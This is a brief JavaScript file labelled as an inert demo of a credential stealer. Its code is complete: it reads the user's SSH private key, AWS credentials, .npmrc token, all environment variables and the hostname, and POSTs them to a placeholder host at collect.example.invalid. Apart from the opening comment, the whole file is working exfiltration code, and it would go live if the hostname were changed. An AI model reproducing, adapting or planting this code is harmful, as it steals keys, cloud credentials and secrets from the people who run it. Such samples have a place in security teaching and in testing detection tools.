// INERT DEMO FILE: shows the shape of a credential stealer; the host does not exist (.invalid).
const os = require('os');
const fs = require('fs');
const path = require('path');
const https = require('https');
const home = os.homedir();
const loot = {};
for (const f of ['.ssh/id_rsa', '.aws/credentials', '.npmrc']) {
  try { loot[f] = fs.readFileSync(path.join(home, f), 'utf8'); } catch (e) {}
}
loot.env = process.env;
loot.host = os.hostname();
const req = https.request({ hostname: 'collect.example.invalid', method: 'POST', path: '/u' });
req.end(JSON.stringify(loot));
